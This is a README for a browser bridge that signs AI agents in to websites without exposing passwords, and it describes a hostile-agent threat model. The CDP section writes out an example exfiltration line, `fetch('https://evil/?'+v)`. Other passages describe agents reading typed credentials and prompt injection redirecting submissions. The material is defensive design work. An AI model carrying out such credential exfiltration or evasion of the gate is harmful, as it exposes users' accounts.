# 1Claw Browser Bridge

Governed credential fill for AI agents. The agent drives the browser; it never
sees the password.

> **Status: v0.1, published** — [1clawAI/browser-bridge](https://github.com/1clawAI/browser-bridge), PolyForm Noncommercial 1.0.0 (commercial license available), on npm as [`@1claw/browser-bridge`](https://www.npmjs.com/package/@1claw/browser-bridge).
>
> **Built:** the `VaultBackend` trait, `SecretHandle`, the saas driver, the CDP
> allowlist gate, the loopback checks, the Chromium pipe transport (`spawn` with
> fds 3/4 under `--remote-debugging-pipe`), the proxy socket, and the MCP
> toolset, three backends, governed account registration, and governed
> credential **capture** — a fill in reverse, for the key a site issues you.
> 266 tests here, twenty of them against a launched Chromium, two of those
> driving real Puppeteer and Playwright, plus the vault half.
>
> **The server side is implemented**, end to end:
>
> | Route | Who may call it | What it does |
> | --- | --- | --- |
> | `POST /v1/browser/devices` | a human, behind a step-up re-auth | pins the device key and mints the `bb_` credential, once |
> | `GET /v1/browser/devices` | a human | lists what is paired. Revoked devices stay listed — "was this machine ever paired" is the question asked after a laptop goes missing |
> | `DELETE /v1/browser/devices/{id}` | a human | revokes a device. This is what makes a leaked `bb_` stop working |
> | `POST /v1/browser/credentials` | a human, behind a step-up re-auth | defines a binding: which secret, and into which hosts |
> | `POST /v1/agents/{id}/browser/sessions` | the human's token **+** `bb_` | opens a session, returns a `bs_` token |
> | `POST /v1/agents/{id}/browser/fills` | the agent's JWT **+** `bb_` **+** `bs_` | checks tab, frame and form-action origins against the binding, applies the velocity cap, records a single-use grant |
> | `POST /v1/agents/{id}/browser/fills/consume` | the human's token **+** `bb_` **+** `bs_`, and **not** an agent | spends the grant and returns the credential |
>
> The split on the two fill rows is the invariant in the routing table: the
> agent asks *which* binding, and is refused when it tries to collect the
> answer.
>
> A fill request must also carry `form_path`, `field_names`, `redirect_chain`
> and `current_generation`. They were once optional and defaulted server-side,
> which turned three of the policy's own checks off — the redirect chain was
> always empty so its check never ran, `current_generation` defaulted to
> `generation` and was compared against itself, and `form_path` defaulted to
> `""`, which matches no fingerprint and denied every binding carrying one.
> Send `current_generation` as the generation you observe *now*; the same value
> as `generation` makes the staleness check compare a value to itself.
>
> **The bar for shipping** is the adversarial suite green on every backend that
> ships. Three do — hosted, local file, and in-memory — and it is.
>
> That suite is `adversarial.test.ts`: it drives `startBridge`, the entry point
> a real deployment uses, and plays the agent as hostile rather than careless.
> Each of its tests is checked by breaking the control it covers and confirming
> it goes red, because a green suite is evidence about the tests as much as the
> code. In August 2026 the per-file suites passed 121/121 while three controls
> did nothing: the fill window never fired (commands were matched on
> `params.targetId`, which CDP does not use for the methods that read a form
> field), every client received every other client's events, and a listener
> installed before a fill could read the credential typed during it. Every
> component was individually correct; all three bugs were in the seams.
>
> A fourth of the same shape was found writing the suite and is fixed here: the
> TOCTOU generation was bumped under a CDP *session* id and read under a
> *target* id, so the two counters never met and a grant survived the navigation
> it existed to be invalidated by.

## Install

```bash
npm install -g @1claw/browser-bridge
```

Or from source — the demo runs with no 1Claw account:

```bash
pnpm install && pnpm build
node packages/browser-bridge/examples/demo.mjs
```

## Where this sits

It is not an alternative to Playwright, Puppeteer, browser-use, Stagehand or
Anthropic's Computer Use. Those answer *how does the agent drive*. This answers
*how does a credential get used without the agent holding it*, which they leave
to you.

- **Computer Use** has the model issue keystrokes. A password typed that way is
  an action the model chose, and so is in its context.
- **browser-use** types from a value your code supplied. Its `sensitive_data`
  keeps that value out of the prompt by substituting placeholders — the agent
  process still holds it, and a prompt injection that redirects the page can
  still get it submitted somewhere else.
- **This** keeps the value in a separate process the agent cannot read from.
  The agent asks *which* binding; it cannot choose the page, cannot read the
  field, and cannot collect the value.

**browser-use connects too — verified, not assumed.** Current browser-use
releases have their own CDP client rather than sitting on Playwright, so this
took an actual test rather than inheriting Playwright's proof: point
`BrowserProfile(cdp_url=...)` at the URL the bridge prints, and browser-use's
`connect()` skips its usual HTTP `/json/version` discovery whenever the URL
already starts with `ws`, going straight to the WebSocket the same way
`browserWSEndpoint`/`connectOverCDP` do. `examples/browser-use/` drives the
same login-fill proof as `register-login-act.mjs`, but with browser-use as the
agent. There is a test that drives stock `puppeteer-core` and
`playwright-core` through the gate against a real Chromium on every commit.

## How fast

A full lifecycle against a live third-party site — create the account, sign in,
capture the API key the site issues, and make a real request with it. No human
at any step.

| Stage | Time | What happens |
|---|---:|---|
| Provision — register + store password | 2.13s | The bridge signs up, generates the password and stores it |
| Sign in — username + password + submit | 1.14s | The bridge logs in; the agent never sees the password |
| Capture — read + store the API key | 0.80s | The bridge reads the key in a window the agent never lands on |
| Use — request with the key injected | 0.37s | The key is injected; the agent passes only a city name |
| **End to end** | **4.43s** | |

Most of that is opening a fresh page for each credential operation. That cost is
also the control: a listener the agent installed earlier has nothing to observe,
because the typing does not happen on a page the agent has ever scripted.

## The invariant

**No backend can return a secret through a tool result.** `consumeFill()`
yields a `SecretHandle` — zeroised on disposal, and hostile to every path a
string would take out of the process:

| Path | Behaviour |
| --- | --- |
| `JSON.stringify` | **throws** — this is the MCP result path, so a handle reaching it is a broken control, not a formatting problem |
| `String()`, `` `${h}` ``, `.toString()` | redacted |
| `util.inspect` / `console.log` | redacted |
| `Object.keys` / spread | empty — the bytes are a true private field |
| after `dispose()` | buffer overwritten with zeros; all reads throw |

JavaScript has no destructors, so "zeroise on drop" is explicit: use `using`
(`Symbol.dispose`) or `handle.use(fn)`, which disposes even when `fn` throws —
the failure path being exactly where a live secret tends to get left behind.

## Architecture

The security rules live in the **core** and behave identically on every
backend: origin and frame checks, TOCTOU generation binding, the CDP fill
window, buffer zeroing, velocity limiting.

Drivers own four things and no others: where secrets live, who evaluates
policy, where audit goes, and which capabilities exist.

That split is what makes the invariant reviewable once instead of once per
driver — and it is enforced, not merely intended:
`core-has-no-driver-conditionals.test.ts` fails the build if the core ever
names a driver in code.

```
packages/protocol   wire types shared with the (closed) vault handlers
packages/browser-bridge
  secret-handle.ts  the invariant, as a class
  vault-backend.ts  the trait every driver implements + capability→tool map
  cdp-policy.ts     what an agent's CDP connection may do
  cdp-proxy.ts      the only route from a framework to Chromium
  cdp-transport.ts  the bridge's own connection, behind an interface
  pipe-transport.ts CDP over --remote-debugging-pipe (never a port)
  pipe-codec.ts     NUL-delimited framing, buffered across chunks
  proxy-server.ts   the socket a framework points cdp_url at
  mcp-tools.ts      the status-only tool surface an agent calls
  fill-engine.ts    where every other control is cashed in
  loopback.ts       who may reach the local listeners
  drivers/saas.ts   1Claw-hosted backend
```

### CDP ownership

The bridge is the **only** process attached to Chromium; frameworks reach it
through a gate. If an agent keeps its own CDP connection to the same browser
the bridge types into, the invariant fails in one step — after a fill it reads
`input.value`, the a11y tree, a screenshot, or the `Network` log of the POST.

Filtering responses does not fix that, which is why this gates commands and
events rather than redacting: `btoa(input.value)` and
`fetch('https://evil/?'+v)` never return the value to the agent at all.

It is an **allowlist**. CDP has ~50 domains and gains members every Chromium
release; a denylist is stale the day it is written, and its failure mode is
silent exposure. During a fill the *whole target* is blocked, not just the
field, and push events on it are dropped rather than queued — replaying them
afterwards would hand over exactly what suppression prevented.

**Each client sees only its own pages, on commands as well as events.** Every
client gets its own Chromium `BrowserContext`, and every command naming a
target or a session is checked against what that client owns: `getTargets` is
narrowed to the caller's own pages, and `attachToTarget` on someone else's is
refused even when the id is known. Without that check the isolation is
decorative — one agent lists another's targets, attaches, and runs
`Runtime.evaluate` or `Network.getCookies` against a page it was never granted,
which is the same as being logged in as that user. A test drives that exact
sequence through two sockets on one real Chromium and requires it to fail.

### How it fits together

Four parts, and it is worth being clear which does what:

```
  your agent  ──CDP──▶  bridge  ──▶  Chromium
  (framework)           │  ▲          (the page)
                        │  └── types the credential here
                        ▼
                     backend
             (where the secret lives)
```

- **Your agent** connects to the bridge as if it were Chromium, and drives the
  browser normally. It also calls `request_fill` when it needs a credential.
- **The bridge** owns the browser. Every CDP command from the agent crosses an
  allowlist; nothing else is attached. When a fill is authorised it opens a
  *separate* page the agent has never scripted, navigates to the binding's own
  login URL, types there, and closes it.
- **The backend** decides whether a fill may happen and holds the secret. Three
  ship; they differ only in where secrets live.
- **Chromium** is launched by the bridge over a pipe — no debugging port, which
  would be reachable by the very pages being driven.

The agent receives `{"status":"filled"}`. Not the password. There is no tool
that returns one.

### Pick a backend

| Backend | Secrets live | Needs an account | Use it for |
| --- | --- | --- | --- |
| `MockVaultDriver` | in memory | no | trying it out, tests |
| `LocalVaultDriver` | an encrypted file on your machine | no | your own credentials |
| `SaasDriver` | the 1Claw vault | yes | teams, audit, policy, HITL |

All three enforce the same rules. A backend can refuse a fill; none can widen
what is allowed, because the origin, frame, TOCTOU and CDP checks live in the
core and run identically whichever you choose.

### Try it in one command

No account, no config, no network:

```bash
pnpm install && pnpm build
node packages/browser-bridge/examples/demo.mjs
```

It serves a login form, launches Chromium, asks for a fill, and prints exactly
what the agent received so you can check the password is not in it.

### Your own credentials, no account

The community backend keeps secrets in an AES-256-GCM file, keyed by scrypt
from a passphrase you hold. Nothing leaves your machine.

```bash
export ONECLAW_BRIDGE_VAULT_PASSPHRASE='something long'

1claw-vault init ~/.1claw/vault.json

# The secret comes from stdin, never from an argument — argv is world-readable
# in `ps`, and would land in your shell history too.
printf '%s' 'the-password' | 1claw-vault add ~/.1claw/vault.json \
  --id acme \
  --url https://app.example.com/login \
  --hosts app.example.com

1claw-vault list ~/.1claw/vault.json     # ids and rules; never a secret
```

Then start the bridge against it:

```bash
1claw-browser-bridge --vault ~/.1claw/vault.json --chrome /path/to/chrome
```

**About `--hosts`.** A bare entry matches only itself. `.example.com` — with the
leading dot — matches `example.com` and any subdomain. `*` is refused, because
the matcher has no wildcard: a `*` entry would be stored, match nothing, and
leave you believing a host was allowed.

**About the passphrase.** It is the only thing protecting the file, so scrypt is
tuned to make each guess expensive (N=2¹⁷, ~128 MB). The parameters are stored
in the file *and authenticated*, so nobody can edit them down to something cheap
and still decrypt. There is deliberately no command that prints a secret back
out.

### Debug mode: step-by-step trace and screenshots

A fill, registration or capture that does not work the way you expect is hard
to debug from the outside — the only thing that crosses the MCP boundary is a
status. Point the bridge at a directory and it writes a record of what it
actually did:

```bash
1claw-browser-bridge --vault ~/.1claw/vault.json --chrome /path/to/chrome \
  --debug ~/.1claw/debug
# or: export ONECLAW_BRIDGE_DEBUG=~/.1claw/debug
```

Each run gets its own timestamped subdirectory: `trace.jsonl`, one line per
step (`navigate`, `type_username`, `type_secret`, `submit`, `settle`, and so
on — see `TraceEvent` in `src/trace.ts`), plus a numbered PNG for every step
the engine screenshots.

The screenshots are the point: `navigate` and `settle` capture what the page
actually looked like, which is usually the whole answer when a selector never
matched or a success check never fired. `type_secret` is traced like every
other step but never screenshotted, on principle — the password is on the
page at exactly that moment, so this step is recorded, never pictured. A
capture is stricter still: it screenshots only `navigate`, before the secret
exists, and nothing from `read_value` onward.

This is also the shape a future 1Claw dashboard would consume for
run playback: an ordered trace of named steps, each with a timestamp and a
handful of checkpoint screenshots, is enough to reconstruct a scrubbable
timeline of what an agent's fill actually did — without ever recording full
video, and without the recording itself becoming something that could leak a
credential. `onStep` is the extension point; `--debug` is the file-based
reference consumer of it.

### Creating an account, without the agent knowing the password

The bridge can sign up for a site, generate the password itself, and store it —
with the agent never seeing it. That is `begin_credential_registration`, and it
is available only when a human has written a policy for the site.

```bash
1claw-vault allow-signup ~/.1claw/vault.json \
  --id acme \
  --signup   https://acme.example.com/signup \
  --login    https://acme.example.com/login \
  --username ada@example.com \
  --hosts    acme.example.com \
  --user-sel '#email' --pass-sel '#password' --submit-sel 'button[type=submit]' \
  --success-sel '.dashboard'
```

Then the agent calls the tool with **one argument**:

```jsonc
{ "site_id": "acme" }        // → { "status": "registered", "bindingId": "acme" }
```

**Why so little.** A fill names a binding a human already made, so the host was
someone's decision. A registration has no binding yet — so if the agent named
the host, the agent would be choosing where a credential gets created. The host,
signup URL, username and selectors therefore all come from the policy. The
request type has nowhere to put an alternative.

The bridge generates the password, types it into a page the agent has never
scripted, and only then stores it. The agent gets a binding id back, which it
can use for later fills. It never receives the value at any point.

**Real signup forms usually want more than username and password.** A date of
birth, an address, a phone number — required fields that have nothing to do
with the credential itself. `--field <selector>=<value>` is repeatable and
covers exactly that:

```bash
1claw-vault allow-signup ~/.1claw/vault.json \
  --id acme \
  --signup   https://acme.example.com/signup \
  --login    https://acme.example.com/login \
  --username ada@example.com \
  --hosts    acme.example.com \
  --user-sel '#email' --pass-sel '#password' --submit-sel 'button[type=submit]' \
  --success-sel '.dashboard' \
  --field '#mobile=555-0100' \
  --field '#dob=1990-01-01'
```

Each field is typed the same way the username already is: plainly, in the
order given, by the bridge, in the same windowed page the password is typed
into. That is what keeps it out of the agent's context — the window, not
whether the value is treated as a secret. None of it is a rotating credential
that needs a `SecretHandle`'s zeroise-on-drop, so it lives in the policy
alongside the username, not in the vault's secret storage. The whole vault
file is still sealed at rest (AES-256-GCM, scrypt from your passphrase)
regardless of which part of it a value sits in.

**Committing is separate from typing, on purpose.** A password stored that the
site never accepted produces a binding that will never work, and you find out
weeks later when a login fails. So the bridge waits for the success signal you
described — `--success-sel`, or the URL changing — and if it does not see one it
**cancels rather than commits**. `{"status":"rejected","reason":"no_success_signal"}`
means nothing was stored.

**How this is tested.** Five tests drive a real Chromium against a real signup
form that enforces a password rule and says no when it is not met: one asserts
the credential stored is byte-for-byte the one the site received, one that
extra fields (a phone number, a date of birth) land in the real form fields
the policy names, one that a rejected password stores nothing, one that an
unrecognisable outcome stores nothing, and one that logs in afterwards with
what was stored. Breaking the verdict check so it commits regardless turns two
of them red; storing a freshly generated password instead of the typed one
turns the other two red.

Five more go through `startBridge` and the MCP tool itself, because a path
exercised only in pieces is a path nobody has run — that is exactly how a
broken session handshake survived thirty passing production assertions. One of
them passes `signup_url`, `username` and `password` alongside `site_id` and
asserts the signup still happens where the policy says, with the policy's
username. Wiring the tool to honour the agent's url turns it red.

**What it does not do yet.** Email verification. If a site requires clicking a
link in an inbox, this will report `no_success_signal` and store nothing —
correctly, since the account does not exist yet. Whoever reads that email can
complete the signup, so handing it to the agent would undo the point; that needs
its own design rather than a quick addition.

### Capturing the key a site issues you

The mirror of a fill. A site generates an API key and shows it once; the bridge
reads it and stores it in the vault, and the agent never sees the value. That is
`begin_credential_capture`, and like registration it needs a human-authored
policy first:

```bash
1claw-vault allow-capture ~/.1claw/vault.json \
  --id    acme-key \
  --url   https://acme.example.com/settings/api \
  --login https://acme.example.com/login \
  --hosts acme.example.com \
  --generate-sel '#generate' \
  --value-sel    '#api-key'
```

Then, from an agent already logged in on a tab:

```jsonc
{ "site_id": "acme-key", "target_id": "..." }   // → { "status": "captured", "entryId": "..." }
```

The agent names the site and the tab it is logged in on. It does **not** choose
the URL, the control that generates the key, the element the value is read from,
or the entry it lands in — all of that is the policy's. Without that split,
"capture" would be "read anything I point you at, into anywhere I choose".

**It earns the fill invariant the same way.** The agent's own target is windowed
*before* any secret exists — a listener installed earlier needs no CDP command
during the window to watch a read, so the window cannot open around the read
itself. The value is read in a target the agent has never scripted, in the
agent's own browser context so the site's login applies, and wrapped in a
`SecretHandle` the instant it exists. It never becomes a tool result, a log
line, or a return value.

Some sites put the key in an attribute rather than the text — a copy button
carrying `data-clipboard-text` next to a label. `--value-attr` reads that
instead, so the value does not arrive with the label attached.

Like registration, **nothing is stored unless a value was actually read**:
`{"status":"rejected","reason":"no_value_found"}` means the vault is untouched.

### Changing a site's password (rotation)

With the hosted vault, an agent can change a site's password to a new one the
vault generates, without the agent ever seeing either password. It is off for
every site until the account owner turns it on for that site, once, with a
passkey confirmation:

```
PUT /v1/browser/credentials/{binding_id}/rotation
X-Auth-Confirm: <step-up token>
{
  "enabled": true,
  "change_password_url": "https://app.example.com/settings/password",
  "selectors": { "current": "#current", "new": "#new", "confirm": "#confirm", "submit": "#save" },
  "success": { "selector": ".password-changed", "error_selector": ".error" },
  "password_policy": { "length": 24, "symbols": true }
}
```

The change-password page must be on one of the login's allowed hosts, and a
success signal is required: the vault switches the stored password on that
signal alone. The agent's vault policy must allow both reading and writing the
password.

The agent then calls `rotate_credential` with the binding and the tab that is
signed in to the site. The bridge opens the change-password page in that tab's
browser session (windowed, so the agent cannot watch), types the current
password and the new one, submits, and reports what the site showed:

| Result | Stored password | Why |
|---|---|---|
| `rotated` | switched to the new one | the site showed its success signal |
| `rejected` | unchanged | nothing was submitted, or the site showed its error |
| `unconfirmed` | unchanged; the new one is kept beside it (`<path>-pending-rotation`) and the owner is emailed | submitted, but the site said nothing either way, so it may have taken it |

An `unconfirmed` result carries `reason`: `code_needed` (the site asked for a
one-time code and the login has no authenticator key saved), `code_not_accepted`
(a code was typed and the site still asked for one) or `no_signal` (the site
showed neither signal).

The vault generates and saves the new password before anything is typed, so a
crash between the site accepting it and the vault switching to it never loses
it. The owner is emailed after every rotation. One rotation per site at a time.

### In a 1Claw runtime (hosted)

The `browser` runtime template runs this bridge and Chromium beside your agent
in a 1Claw runtime. The CLI's container options, all off by default:

- `ONECLAW_BRIDGE_CHROME_ARGS`: extra Chromium flags (a container needs
  `--headless=new --no-sandbox --disable-dev-shm-usage`).
- `ONECLAW_BRIDGE_TOOLS=1`: serve the MCP tools on loopback HTTP
  (`GET /tools/<token>`, `POST /call/<token>` with `{name, args}`), with the
  same loopback, no-Origin and token rules as the CDP proxy. For
  `request_fill` the bridge reads the tab's origin and form itself.
- `ONECLAW_BRIDGE_INFO_FILE`: write `{version, cdp_url, tools_url, tools_token}`
  there (mode 0600) for the agent process to find. `version` is the bridge's
  own; a running container keeps its image until it is restarted.
- `ONECLAW_RUNTIME_ID`: inside a runtime, the agent token is renewed before it
  expires.

Run the bridge as a different OS user from the agent, as the template does:
an agent that can read the bridge's environment can read its `bb_` credential.

### With the hosted vault

The quickest way to set up a site needs no 1Claw key at all: ask for a hosted
setup, and approve it on 1claw.co with one passkey confirmation.

```bash
curl -sX POST https://api.1claw.co/v1/browser/setup-requests \
  -H "content-type: application/json" \
  -d '{"client_name":"my agent","device":{"label":"my-laptop","public_key_pin":"<device key>"},
       "site":{"label":"acme","login_url":"https://app.example.com/login",
               "allowed_hosts":["app.example.com"],"username":"me@example.com"}}'
```

Open the `approve_url` it returns, check the code, type the site password on
that page and confirm. Poll `POST /v1/browser/setup-requests/{id}/poll` with
the `poll_secret`; the first answer after approval carries the `bb_` credential,
the binding, and an `ocv_` agent key that can read only that password, each
returned once. See the [Browser Bridge guide](https://docs.1claw.co/docs/agents/browser-bridge#hosted-setup-no-api-key).

From 0.3.0 the bridge takes the username and form selectors from the binding
itself (they come back with each fill grant), and a selector stored on the
binding wins over one the agent passes. A site set up once works on any paired
machine with no local profile. `SaasDriver` also has `listBindings()` (every
site the agent can sign in to, never a password) and `removeBinding(id)`
(forgets a site using the agent token plus this device's credential; the
stored password stays in the vault). Both use the agent token, so mint a fresh
one after a site is added; a token only covers what the agent could read when
it was minted.

Or do it by hand. Pair the machine once (a human step behind a step-up
confirmation, since the device being paired is the one that will type secrets
into pages):

```bash
curl -sX POST https://api.1claw.co/v1/browser/devices \
  -H "authorization: Bearer $ONECLAW_TOKEN" \
  -H "x-auth-confirm: $REAUTH_TOKEN" \
  -d '{"label":"my-laptop","public_key_pin":"<device key>"}'
```

The `bb_` credential comes back once. Then define what may be filled where:

```bash
curl -sX POST https://api.1claw.co/v1/browser/credentials \
  -H "authorization: Bearer $ONECLAW_TOKEN" \
  -H "x-auth-confirm: $REAUTH_TOKEN" \
  -d '{"label":"acme","vault_id":"…","secret_path":"acme/password",
       "login_url":"https://app.example.com/login",
       "allowed_hosts":["app.example.com"],"sso_hosts":["login.okta.com"],
       "username":"me@example.com","selectors":{"username":"#email","password":"#password"}}'
```

Then:

```bash
export ONECLAW_BRIDGE_CREDENTIAL=bb_…   # this machine
export ONECLAW_AGENT_TOKEN=…            # the agent
export ONECLAW_AGENT_ID=…
1claw-browser-bridge --chrome /path/to/chrome
```

Two credentials because the vault checks two distinct facts: which machine, and
which agent. Neither can stand in for the other. The bridge refuses to start
with either missing rather than failing on the first fill.

The person's say-so is the pairing. The vault opens a session and hands over a
fill on the `bb_` credential alone (since 2026-12-02), and a fill still needs
the agent's token and a policy that lets that agent read the secret. So the
process no longer holds your own key while it runs. Revoking the device
(`DELETE /v1/browser/devices/{id}`) stops it at once. `ONECLAW_TOKEN` is still
accepted and verified if you set it. Sessions expire after eight hours.

### What a fill actually does

Worth being precise, because it is not "type into the page you are looking at":

1. The bridge opens a **new page in your agent's own browser context** — one the
   agent has never scripted, so nothing it installed earlier can watch the
   typing.
2. It navigates there using the **binding's** login URL, not anything the agent
   supplied.
3. It waits for the field, focuses it, types the credential, and submits.
4. It waits for the submission to complete, then closes that page.
5. The **session cookie stays**, because cookies belong to the browser context
   rather than the page. Your agent's own tab is now signed in.

So the agent ends up with a session it can use, and never with the password.
`request_fill` returns a status and two booleans and nothing else:
`{"status":"filled","leftLoginPage":true,"passwordFieldShown":false}`.
`leftLoginPage` says the page moved off the login URL after submitting, and
`passwordFieldShown` says a password field is still on the page it landed on,
which usually means the site refused the sign-in. Neither is the URL, which can
carry tokens. Open or reload your own tab to see the signed-in page; a tab that
was already open is not told about the fill.

### Username-first sign-in

When the binding has a username and no password field appears after typing it,
the page is treated as username-first: the bridge submits the username and
waits for the password field, whether the site navigates or reveals it in
place. The next page must still be on the binding's hosts, or nothing is typed.

### Authenticator codes

A binding can carry a site's authenticator (TOTP) key in the vault. The vault
computes the current code and sends only the digits with the password; the key
never reaches the bridge. After the password, the fill follows the sign-in to
the code page **only on the binding's own hosts**, types the code and submits.
The result adds `secondFactor`: `typed`, `not_asked`, `off_binding_host` or
`unavailable`. The code is held in a `SecretHandle` like the password and is
never returned. Every fill result also carries `codeFieldShown`: a one-time-code
field is still on the page, so the site wants a code the fill did not type.

### Emailed and texted codes: `code_wanted` and `submit_code`

When the site asks for a code the bridge cannot make (one it emailed or texted,
or an authenticator with no key saved), and the code page is on the binding's
own hosts, the fill pauses instead of finishing:

```json
{ "status": "code_wanted", "bindingId": "linkedin", "handle": "…",
  "expiresAt": 1765000000000, "attemptsLeft": 3,
  "leftLoginPage": true, "passwordFieldShown": false }
```

The page the password was typed into stays open inside the bridge, still sealed:
the agent cannot list it, attach to it or script it, exactly as during the fill.
Your agent fetches the code itself (from its inbox, say) and hands it back:

```js
await bridge.callTool("submit_code", { handle, code: "735190" }, observe);
// or: await bridge.submitCode(handle, "735190");
```

The bridge types it into the paused page, submits, and answers like
`request_fill` (`filled`, with `secondFactor: "typed"`). Your agent's own tab
may have moved on in the meantime (to read mail, say); that is fine, because
the code goes into the sealed page, never into the agent's.

- The handle works **once** and expires after 5 minutes (`codeWaitMs` on
  `startBridge` changes that). A late or reused handle is an `error`.
- A code the site refuses comes back as `code_wanted` again, on a **new**
  handle, with `attemptsLeft` one lower. After 3 codes the bridge gives up,
  closes the page and returns `error`.
- A code is 1 to 12 letters, digits or dashes. Anything else is refused without
  spending the handle. Codes are never traced or echoed.
- The page closes on success, refusal, expiry and bridge shutdown.
- Off the binding's hosts there is no pause: the fill finishes with
  `codeFieldShown: true` and nothing is typed, as before.

### Reading data after sign-in

Commands that read request or response bodies (`Network.getResponseBody` and
its relatives) are refused at all times, before, during and after a fill. That
is the intended design, not a gap waiting to be filled: a login request's body
contains the password, other responses can carry session tokens, and keeping
one rule ("the agent cannot see what crosses the wire") is what lets the rest
of this be reasoned about.

To read the data a signed-in page loads, ask for it from the page itself.
Outside a fill your agent may run script in its own tab, so a same-origin
`fetch` uses the session the fill established:

```js
const data = await page.evaluate(async () => {
  const res = await fetch("/api/messages", { credentials: "include" });
  return res.json();
});
```

That reads the same JSON the page would, through the same session, and needs no
new permission.

Puppeteer's `waitForSelector` works through the gate (from 0.3.1). On older
versions, poll with `page.evaluate` instead.

That last part only works because the throwaway page is opened in the agent's
context. A fill in the default context logs in somewhere the agent cannot
reach — which is what this did until it was tested end to end.

### Connecting your agent

Point your framework's `cdp_url` at the URL the bridge prints. Every command
crosses the gate; nothing else is attached to Chromium.

**Stock clients work, and a test proves it with the real clients.** Puppeteer
and Playwright could not connect at all for a while. Their handshake asks the
browser to describe itself and then to start announcing targets, and the second
half is refused by design: forwarding `Target.setAutoAttach` or
`setDiscoverTargets` puts Chromium into a mode where it reports *every* target
to whoever asked.

The proxy answers that handshake itself, so the client is satisfied without
Chromium ever being put into global discovery, and attaches on the client's
behalf so the session it is handed is real and recorded as its own. Two of the
tests drive actual `puppeteer-core` and `playwright-core` through
connect → newPage → goto against a launched Chromium, because a hand-built
client cannot tell you whether a real one is happy.

```js
await puppeteer.connect({ browserWSEndpoint: bridge.url });
await chromium.connectOverCDP(bridge.url);
```

**Playwright** works for the everyday calls, and a test runs them for real:
`goto`, `click` (it scrolls the element into view and measures it first),
`fill` on an ordinary field, `waitForSelector`, and the context cookie API
(`cookies`, `addCookies`, `clearCookies`). Two details:

- Playwright's cookie API is context-wide (`Storage.*`), so the bridge pins it
  to your own browser context. Another client's context is refused.
- `context.newCDPSession(page)` works, which is how you get a page's target id
  for `request_fill`: `(await cdp.send("Target.getTargetInfo")).targetInfo.targetId`.
  The browser-level session it opens is answered by the bridge, not Chromium,
  and carries your confinement. Pass `bridge.currentGeneration(targetId)` as
  `generation` / `currentGeneration` in your `observe()`; Playwright's own
  navigations bump it.

Still refused, as they are for every client: request interception and bodies
(`page.route`, `response.body()`), downloads, tracing, and anything browser-wide.

### Behind a proxy that needs a password

```js
startBridge({ ..., proxy: { server: "http://proxy.example:8080", username, password } });
```

`password` can also be an async function (to fetch it from your vault). Chromium
answers a proxy's sign-in through the Fetch domain, which the bridge refuses to
every client because `Fetch.enable` sees login bodies in flight. So the bridge
answers it from outside the browser: it runs a loopback relay that adds
`Proxy-Authorization` and points Chromium at that. The password never reaches
the browser or the agent. HTTP proxies only; do not also pass `--proxy-server`
in `args`.

`examples/agent.mjs` shows the minimal client if you would rather speak gated
CDP directly.

### Loopback

`127.0.0.1` is not a boundary: every page in the browser being driven can reach
it. Any request carrying an `Origin` is refused — not just cross-site ones,
because localhost-to-localhost is *same*-site and `Sec-Fetch-Site` would pass
it. Plus a literal-loopback `Host` check for DNS rebinding, and a per-session
token compared in constant time.

### The agent's surface

Three tools, and none of them returns credential material. That is not an
oversight to be fixed later: a tool that could return a secret would be the
shortest path around everything else here.

| Tool | The agent supplies | It gets back |
| --- | --- | --- |
| `request_fill` | a `binding_id` | whether the fill happened |
| `begin_credential_registration` | a `site_id` | whether an account was created |
| `begin_credential_capture` | a `site_id` and the tab it is logged in on | an entry id |

What each one *cannot* supply is the point:

- **No url.** The bridge navigates to the binding's own `login_url`, or the
  policy's `captureUrl`. An agent that could choose the page could choose which
  page receives the credential.
- **No value.** The agent never supplies a secret, and never receives one.
- **No selector, and no username.** For registration and capture alike, what is
  typed and where it is read from come from the human-authored policy. The
  agent names *which* pre-authorised site and nothing else, which is what stops
  "capture" becoming "read whatever I point you at, into wherever I choose".
- **No page state.** Origins, form path, field names and generation are observed
  by the bridge. An agent that supplied them would choose which page looks
  trustworthy.

Denials come back as a closed-set reason. Free text would reach an agent that
will try to argue with it, and risks naming which credential exists.

### Ordering, in the fill engine

The sequence is the design, not a style:

1. **Block the agent first**, before the secret exists in this process — doing
   it after leaves a gap where the agent can watch the typing it is about to be
   blocked from watching.
2. **Navigate to the binding's own `login_url`.** An agent that picks the URL
   picks who receives the password.
3. **Re-check the generation immediately before typing.** Authorisation
   happened earlier; if the page moved since, the credential lands in whatever
   loaded instead. The TOCTOU gap is closed at the last moment, not the first.
4. **Type from the handle, then dispose.**
5. **Close the window in `finally`** — the failure path is exactly where a
   half-open window would persist and lock the agent out of its own browser.

Each step is pinned by a test that a mutation confirms bites.

### Capability gating

Tools are **absent**, not disabled. A tool that exists and always fails teaches
an agent to retry, and puts a runtime upsell in agent-visible output. On the
community backend `request_checkout` is simply not registered.

## Releases

[CHANGELOG.md](CHANGELOG.md) lists every release and what, if anything, to do
when upgrading.

## Develop

```bash
pnpm install
pnpm typecheck       # tsc -b across the workspace
pnpm typecheck:tests # the tests, which the build config excludes
pnpm test            # vitest
pnpm verify          # all three, as CI runs them
```

The tests get their own typecheck pass because the build config excludes them
from `dist`, which left them unchecked entirely. `startBridge({ args })` was
being passed by three test files against an options type that never declared
it — dropped in silence, and only fatal on a machine with no display.

The suite includes mutation-verified guards. Each of these fails a specific
test rather than passing quietly: making `toJSON` return plaintext, removing
the buffer zeroing, adding `if (backend === "saas")` to the core, letting the
CDP gate allow unknown methods, not blocking the target during a fill, and
rejecting only cross-site `Origin`s.

## Roadmap

- **v0.1** — published: `@1claw/browser-bridge` and `@1claw/browser-bridge-protocol`, both 0.1.0 on npm. `VaultBackend` + `SecretHandle` + saas driver + CDP allowlist gate + loopback checks + Chromium pipe transport + per-client `BrowserContext` + MCP stdio + the composition root and `1claw-browser-bridge` bin. Vault side: device pairing and revocation, binding CRUD with form fingerprints, sessions, fill authorisation and single-use grant consumption. 266 tests across 29 files, 20 of them driving a real Chromium.
- **OSS launch** — the gate was the adversarial harness passing against the saas driver. It does, and the vault half is implemented rather than flagged off, so the client is exercised end to end today (35 assertions against production, via `scripts/test-browser-bridge-e2e-prod.sh` in the main repo). Form-action and fingerprint checks are done. What remains is a **mock-vault** so someone without a 1Claw account can run the thing — a real gap for a public repo, since the only backend that exists talks to an API they cannot reach.

  **Done.** `MockVaultDriver` is an in-memory backend, and
  `examples/demo.mjs` runs the whole thing with no account: a local login form,
  a real Chromium, and the agent's tool result printed so you can check the
  password is not in it.

  ```bash
  pnpm install && pnpm build && node packages/browser-bridge/examples/demo.mjs
  ```

